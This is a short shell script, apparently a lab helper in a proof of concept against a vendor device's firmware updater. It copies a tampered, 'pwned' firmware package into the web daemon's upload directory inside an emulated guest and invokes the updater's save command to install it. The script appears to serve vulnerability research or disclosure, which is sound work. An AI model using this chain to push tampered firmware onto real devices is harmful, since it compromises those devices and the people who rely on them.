#!/bin/sh
# Lab helper (not vendor code; optional variant, see run_vm_poc.py "serial-save"). It places the
# re-packed vendor package where the vendor web daemon stores browser uploads (aistreamer strings
# "/var/www/images/tmp" and "%s/u%06u") and runs the updater's documented form with the model-prefix
# comparison enabled:
#     /etc/init.d/firmware save 0 /var/www/images/tmp/u000001 0
# (the web upload path of this firmware version was observed to call "save 1", see run_vm_poc.py).
# The package is carried into the guest inside the initramfs (/lab/pkg, 6th argument of
# build_initramfs.py); the real HTTP entry is exercised by run_vm_poc.py itself.
export PATH=/bin/:/sbin/:/usr/bin/:/usr/sbin:/usr/local/sbin:/usr/local/bin
mkdir -p /var/www/images/tmp
U=/var/www/images/tmp/u000001
rm -f $U
cp /lab/pkg/A1D-504-S1.06.18-AC-pwned.upg $U
echo "[poc] package in the upload directory: $(ls -l $U | cut -c20-)  sha256=$(sha256sum $U | cut -d' ' -f1)"
echo "[poc] the command aistreamer runs after a browser upload:"
echo "[poc] /etc/init.d/firmware save 0 $U 0"
/etc/init.d/firmware save 0 $U 0
echo "[poc] firmware save exit=$?"
echo "### UPLOAD-DONE-1"
